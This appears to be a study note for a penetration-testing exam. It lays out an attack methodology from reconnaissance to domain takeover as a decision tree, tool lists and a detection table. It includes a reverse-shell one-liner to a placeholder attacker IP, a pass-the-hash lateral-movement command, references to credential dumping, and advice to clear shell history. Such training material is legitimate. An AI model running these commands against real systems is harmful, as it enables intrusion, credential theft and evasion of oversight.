# ⚔️ 01_Attack_Methodology
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ START_HUB]]

> [!TLDR]
> **WHEN:** Executing the penetration test from start to finish.
>
> **FLOW:** RECON → ENUM → EXPLOIT → PRIVESC → LATERAL → DOMAIN ADMIN
>
> **PRIMARY CHECKS:** Service Version, Config Files, User Context, Domain Role
>
> **GOAL:** Systematic progression from external access to full domain control.

---

## 🎯 OBJECTIVE

Follow a structured, repeatable methodology to ensure no attack vector is missed and to maintain momentum during the exam.

---

# 🔎 01 — DISCOVERY

## The Cycle

```text
1. Reconnaissance (What is there?)
2. Enumeration (How is it configured?)
3. Exploitation (Can I get in?)
4. Privilege Escalation (Can I go higher?)
5. Lateral Movement (Where else can I go?)
6. Domain Dominance (Can I own everything?)
```

> [!CHECK]  
> **Ask at every stage:**
> - What do I know?
> - What do I need?
> - What is the next logical step?

---

# 🧭 02 — DECISION TREE

```text
                     START
                          │
                          ▼
                 External Recon?
                    │           │
                   YES          NO (Internal)
                    │           │
                    ▼           ▼
              Web/Service    Internal Scan
              Enum           (SMB/LDAP)
                    │           │
                    ▼           ▼
              Initial Access   Cred Hunting
                    │           │
                    ▼           ▼
              User Shell       Local Privesc?
                    │           │
                    ▼           ▼
              Local Enum       YES → Root/System
                    │           │
                    ▼           NO
              Privesc?          │
                    │           ▼
                   YES      Lateral Movement
                    │           │
                    ▼           ▼
              Root/System    New Host?
                    │           │
                    ▼           ▼
              AD Enum?       YES → Repeat
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Domain Admin   Cleanup/Report
```

---

# 💥 03 — EXECUTION PHASES

## Phase 1 — Reconnaissance & Enumeration

> [!WHEN]  
> Beginning of engagement.

### ACTION
- **Network:** `nmap`, `masscan`.
- **Web:** `gobuster`, `ffuf`, `burp`.
- **Services:** `enum4linux`, `ldapsearch`, `snmpwalk`.

---

## Phase 2 — Initial Access

> [!WHEN]  
> Vulnerability identified.

### ACTION
- **Exploit:** Public CVE, Misconfiguration, Weak Creds.
- **Shell:** Reverse shell, Web shell, RDP/SSH.

```bash
# Example: Gaining Shell
nc -lvnp 4444
# Target: bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
```

---

## Phase 3 — Privilege Escalation

> [!WHEN]  
> Low-privilege user obtained.

### ACTION
- **Linux:** `linpeas`, SUID, Sudo, Cron, Kernel.
- **Windows:** `winpeas`, Services, Registry, Tokens, Unquoted Paths.

```powershell
# Example: Windows Check
.\winPEASx64.exe quiet cmd
```

---

## Phase 4 — Lateral Movement & AD

> [!WHEN]  
> Local admin or domain user obtained.

### ACTION
- **Creds:** Dump LSASS, SAM, NTDS.dit.
- **Move:** PsExec, WMI, WinRM, RDP, Pass-the-Hash/Ticket.
- **AD:** BloodHound, Kerberoasting, ACL Abuse, DCSync.

```bash
# Example: Lateral Move
impacket-psexec DOMAIN/Admin@TARGET_IP -hashes :NTLM_HASH
```

---

# 🧪 04 — VERIFICATION

After each phase:

```bash
# Who am I?
whoami / all
id

# Where am I?
hostname
ip a

# What can I see?
net view / domain (Windows)
ldapsearch ... (Linux)
```

> [!SUCCESS]  
> Confirm context change before proceeding.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Maintain operational security.

### ACTION
- Remove uploaded tools if possible.
- Clear history (`history -c`).
- Restore modified configs if required by RoE.

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
METHODOLOGY
│
├── Recon (Find It)
├── Enum (Understand It)
├── Exploit (Enter It)
├── Privesc (Own It)
├── Lateral (Spread)
└── AD (Dominate)
```

---

# ⚡ 07 — QUICK REFERENCE

|Phase|Key Tool|
|---|---|
|Recon|`nmap`|
|Web Enum|`ffuf`/`burp`|
|Lin Privesc|`linpeas`|
|Win Privesc|`winpeas`|
|AD Enum|`bloodhound`|
|Lateral|`impacket`/`evil-winrm`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Phase|Detection|
|---|---|
|Recon|Scan signatures|
|Exploit|AV/EDR alerts|
|Privesc|Process creation anomalies|
|Lateral|Unusual SMB/RDP traffic|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Methodology prevents rabbit holes.** If you are stuck, go back to Enumeration.

> [!TLDR]  
> **1. Find → 2. Understand → 3. Enter → 4. Elevate → 5. Spread → 6. Own.**

---

Next: **02_Target_Tracking**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ START_HUB]]  ·  Manual home → [[README]]

